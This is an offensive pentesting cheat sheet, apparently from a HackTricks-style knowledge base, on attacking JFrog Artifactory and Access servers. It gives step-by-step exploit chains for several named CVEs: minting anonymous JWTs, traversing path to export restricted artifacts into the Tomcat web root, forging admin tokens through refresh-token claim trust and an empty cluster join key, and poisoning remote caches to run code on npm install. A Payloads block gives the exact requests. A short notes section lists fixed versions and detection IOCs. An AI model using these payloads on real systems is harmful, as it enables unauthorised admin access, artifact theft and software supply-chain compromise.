# Artifactory Hacking Guide

`network-services-pentesting/pentesting-web/artifactory-hacking-guide.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/artifactory-hacking-guide.md)

> JFrog Artifactory/Access attack surface: anonymous-JWT minting via filter/router path mismatches, ACL-free object hydration + traversal export to web root, refresh-token claim-trust privesc, empty cluster-join-key unauth admin, and remote-cache poisoning.

## Fire when you see (fingerprints)
- /artifactory/ and /access/ paths; jf-router/Traefik route ^/artifactory/(.*)$ -> Tomcat localhost:8081
- Access router on port 8082; backend Tomcat port 8081 reachable
- /api/v1/aws/token (AWS token-exchange auth filter)
- /artifactory/ui/stashResults and /stashResults/export (deprecated stash feature)
- /access/api/v1/registry/join (unauthenticated node-enrollment, text/plain JWT body)
- /artifactory/api/security/token (refresh-token endpoint)
- GET/POST /artifactory/api/repositories/{repoKey} config APIs; {repoKey}-cache repos
- Tomcat root ROOT webapp; SESSION cookie; X-Requested-With: artUI header
- Access log: 'Adding join key with kid: e3b0c442...'


## Detection
- Trailing-slash filter mismatch: POST /access/api/v1/aws/token/ with {} -> anonymous JWT
- Use minted JWT on /artifactory/api/system/version to confirm user-role access
- Empty-join-key fingerprint: send empty-string-kid JWT vs decoy-kid JWT to /registry/join, interpret the PAIR (signature-mismatch+unknown-kid = vulnerable)
- Path-parser differential: curl -si --path-as-is 'https://artifactory/artifactory/..;/index.html' returns Tomcat root index
- Enumeration oracle: stashResults quick result for existing vs nonexistent artifact paths gives distinguishable outcomes


## Exploitation
- Anonymous JWT chain (CVE-2026-42018/CVE-2026-69107): (1) trailing-slash skips AWS filter -> anonymous fallback context -> @SkipAuthorization token mints user JWT; (2) stashResults hydrates attacker repoKey/relativePath FileInfo without ACL + getSession(true) poisons session; (3) export dereferences stashed SHA1 blob and ../-prefixed stash name traverses out of export root into Tomcat ROOT; (4) ..;/ router differential fetches the exported blob unauthenticated
- Refresh-token claim trust (CVE-2026-65616): edit companion access-token JWT (strip /users/ from iss, set scp=applied-permissions/admin, any signature) + original valid refresh_token -> signed admin token
- Empty cluster-join-key (CVE-2026-82329): forge HS256 JWT signed with 32 bytes 0x20, kid=SHA256(""), to /registry/join -> HTTP 201 admin-scoped Access token
- Remote-cache poisoning (admin): repoint remote repo upstream URL, delete {repoKey}-cache metadata+tarball, re-fetch to repopulate with attacker package at same name/version


## Escalation
- Anonymous request -> arbitrary restricted-artifact read (exfil via Tomcat web root), constrained arbitrary-file-write if attacker controls source content/filename
- Access-audience admin token -> exchange for applied-permissions/admin audience *@* accepted by Artifactory admin APIs
- Cache poisoning -> code execution on next fresh npm install/ci via postinstall (only if no pinning lockfile)


## Bypasses
- Path variants: trailing/duplicate separators, encoded separators, dot segments, path parameters (..;) to defeat AntPathRequestMatcher vs JAX-RS router mismatch
- Empty string passes hex-format-only join-key validation -> deterministic key
- curl --path-as-is to preserve raw path (curl normally normalizes dot segments)
- Content-addressed system: valid digest/metadata object == read permission in low-level export


## Payloads
```
curl -X POST 'https://artifactory/access/api/v1/aws/token/' -H 'Content-Type: application/json' -d '{}'
STASH='../opt/jfrog/artifactory/app/artifactory/tomcat/webapps/ROOT/markertag' ; POST /artifactory/ui/stashResults?name=$STASH [{"type":"quick","repoKey":"sample-repo","relativePath":"builds/sample/..."}]
POST /artifactory/ui/stashResults/export?name=$STASH {"path":"/tmp"}
curl -si --path-as-is 'https://artifactory/artifactory/..;/markertag-20260713.112308/sample-v1.0.0'
POST /artifactory/api/security/token grant_type=refresh_token&refresh_token=$VALID&access_token=$FORGED_ADMIN
POST /access/api/v1/registry/join (text/plain) <HS256 JWT signed with 32 bytes 0x20, kid=e3b0c442...>
```


## Tools
- curl --path-as-is -D headers -c/-b cookies
- Guillaume Quéré Artifactory Hacking Guide (errno.fr)
- Bishop Fox CVE-2026-82329 probe


## Notes
- Fixed versions: CVE-2026-82329 in 7.111.21/7.117.28/7.125.20/7.133.29/7.146.38/7.161.20; CVE-2026-42018 in 7.146.8; CVE-2026-69107 in 7.104.16/7.111.14/.../7.146.8; CVE-2026-65616 refresh-signature in 7.146.27
- kid=SHA256("")=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855; HS256 key = PKCS#7-pad of empty = 32 bytes 0x20
- Don't claim RCE from cache poison without accounting for lockfile pinning / cached installs; admin access alone != code exec
- Detection IOCs: anonymous token desc 'Generated access token for Aws assumed role token exchange', name-yyyyMMdd.HHmmss dirs under Tomcat root, /artifactory/..;/ raw URLs


## Related
- login-bypass/README.md
- 403-and-401-bypasses.md
- idor.md
- file-inclusion/README.md
- proxy-waf-protections-bypass.md
- tomcat/README.md#path-traversal-exploit
- hacking-jwt-json-web-tokens.md
- dependency-confusion.md

